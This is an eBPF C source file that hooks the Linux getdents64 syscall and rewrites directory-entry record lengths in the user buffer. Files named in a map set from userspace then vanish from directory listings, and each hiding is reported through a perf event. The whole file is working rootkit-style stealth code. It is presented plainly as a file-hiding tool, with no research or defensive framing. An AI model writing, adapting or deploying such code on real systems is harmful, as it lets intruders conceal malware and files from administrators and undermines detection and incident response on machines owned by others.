// filter_getdents64.bpf.c
// SPDX-License-Identifier: GPL-2.0
//
// eBPF CO-RE program to hide files from directory listings
// Hooks getdents64 syscall and modifies the returned buffer
// Files to hide are configured via BPF map from userspace

#include "vmlinux.h"
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>
#include <bpf/bpf_core_read.h>

#define TASK_COMM_LEN 16
#define MAX_ENTRIES 64
#define MAX_FILENAME 64
#define MAX_HIDDEN_FILES 32

// linux_dirent64 structure offsets:
// d_ino:    offset 0,  size 8  (u64)
// d_off:    offset 8,  size 8  (u64)  
// d_reclen: offset 16, size 2  (u16)
// d_type:   offset 18, size 1  (u8)
// d_name:   offset 19, variable length string

#define DIRENT64_D_RECLEN_OFF 16
#define DIRENT64_D_NAME_OFF   19

// Context saved between syscall entry and exit
struct syscall_data {
    __u64 dirp;      // User buffer pointer
    __u32 count;     // Buffer size
};

// Hash map: tid -> syscall context
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 8192);
    __type(key, __u32);
    __type(value, struct syscall_data);
} data_map SEC(".maps");

// Map of filenames to hide (key = filename, value = 1 if should hide)
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, MAX_HIDDEN_FILES);
    __type(key, char[MAX_FILENAME]);
    __type(value, __u8);
} hidden_files SEC(".maps");

// Per-CPU scratch buffer for filename reading
struct {
    __uint(type, BPF_MAP_TYPE_PERCPU_ARRAY);
    __uint(max_entries, 1);
    __type(key, __u32);
    __type(value, char[MAX_FILENAME]);
} name_buf SEC(".maps");

// Event for userspace notification
struct hide_event {
    __u32 pid;
    __u32 tid;
    char comm[TASK_COMM_LEN];
    char filename[MAX_FILENAME];
};

struct {
    __uint(type, BPF_MAP_TYPE_PERF_EVENT_ARRAY);
    __uint(key_size, sizeof(__u32));
    __uint(value_size, sizeof(__u32));
} events SEC(".maps");

// Check if filename should be hidden (lookup in map)
static __always_inline int should_hide_file(const char *name)
{
    char lookup_key[MAX_FILENAME] = {};
    
    // Copy filename to lookup key
    #pragma unroll
    for (int i = 0; i < MAX_FILENAME - 1; i++) {
        lookup_key[i] = name[i];
        if (name[i] == '\0') break;
    }
    
    __u8 *val = bpf_map_lookup_elem(&hidden_files, lookup_key);
    return val != NULL;
}

// Hook syscall entry: save buffer address
SEC("kprobe/__x64_sys_getdents64")
int BPF_KPROBE(getdents64_entry, const struct pt_regs *regs)
{
    __u64 pid_tgid = bpf_get_current_pid_tgid();
    __u32 tid = (__u32)pid_tgid;
    
    struct syscall_data data = {};
    
    // Read syscall arguments from pt_regs
    // getdents64(unsigned int fd, struct linux_dirent64 *dirp, unsigned int count)
    data.dirp = PT_REGS_PARM2_CORE(regs);
    data.count = PT_REGS_PARM3_CORE(regs);
    
    if (data.dirp == 0) {
        return 0;
    }
    
    bpf_map_update_elem(&data_map, &tid, &data, BPF_ANY);
    return 0;
}

// Hook syscall exit: scan and hide target files
SEC("kretprobe/__x64_sys_getdents64")
int BPF_KRETPROBE(getdents64_exit, long ret)
{
    // ret is the number of bytes read, or error
    if (ret <= 0) {
        return 0;
    }
    
    __u64 pid_tgid = bpf_get_current_pid_tgid();
    __u32 tid = (__u32)pid_tgid;
    __u32 pid = pid_tgid >> 32;
    
    // Retrieve saved context
    struct syscall_data *data = bpf_map_lookup_elem(&data_map, &tid);
    if (!data) {
        return 0;
    }
    
    __u64 dirp = data->dirp;
    bpf_map_delete_elem(&data_map, &tid);
    
    // Get scratch buffer for filename
    __u32 zero = 0;
    char *fname = bpf_map_lookup_elem(&name_buf, &zero);
    if (!fname) {
        return 0;
    }
    
    __u64 offset = 0;
    __u64 prev_offset = 0;
    __u16 prev_reclen = 0;
    __u64 bytes_read = (__u64)ret;
    
    // Iterate through directory entries
    for (int i = 0; i < MAX_ENTRIES; i++) {
        if (offset >= bytes_read) {
            break;
        }
        
        // Read d_reclen (2 bytes at offset 16)
        __u16 reclen = 0;
        int err = bpf_probe_read_user(&reclen, sizeof(reclen), 
                                       (void *)(dirp + offset + DIRENT64_D_RECLEN_OFF));
        if (err || reclen == 0 || reclen > 512) {
            break;
        }
        
        // Bounds check
        if (offset + reclen > bytes_read) {
            break;
        }
        
        // Read filename (starts at offset 19)
        __builtin_memset(fname, 0, MAX_FILENAME);
        err = bpf_probe_read_user_str(fname, MAX_FILENAME, 
                                       (void *)(dirp + offset + DIRENT64_D_NAME_OFF));
        if (err <= 0) {
            prev_offset = offset;
            prev_reclen = reclen;
            offset += reclen;
            continue;
        }
        
        // Check if this file should be hidden
        if (should_hide_file(fname)) {
            // HIDE THE FILE by modifying previous entry's d_reclen
            // This makes the previous entry "swallow" the current one
            if (prev_reclen > 0 && prev_offset < offset) {
                __u16 new_reclen = prev_reclen + reclen;
                bpf_probe_write_user((void *)(dirp + prev_offset + DIRENT64_D_RECLEN_OFF),
                                     &new_reclen, sizeof(new_reclen));
                
                // Send notification event
                struct hide_event evt = {};
                evt.pid = pid;
                evt.tid = tid;
                bpf_get_current_comm(&evt.comm, sizeof(evt.comm));
                
                // Copy filename to event
                #pragma unroll
                for (int j = 0; j < MAX_FILENAME - 1; j++) {
                    evt.filename[j] = fname[j];
                    if (fname[j] == '\0') break;
                }
                
                bpf_perf_event_output(ctx, &events, BPF_F_CURRENT_CPU, 
                                      &evt, sizeof(evt));
                
                // Continue scanning - there might be more files to hide
                // Don't update prev_offset/prev_reclen since we merged
                offset += reclen;
                continue;
            }
        }
        
        prev_offset = offset;
        prev_reclen = reclen;
        offset += reclen;
    }
    
    return 0;
}

char LICENSE[] SEC("license") = "GPL";
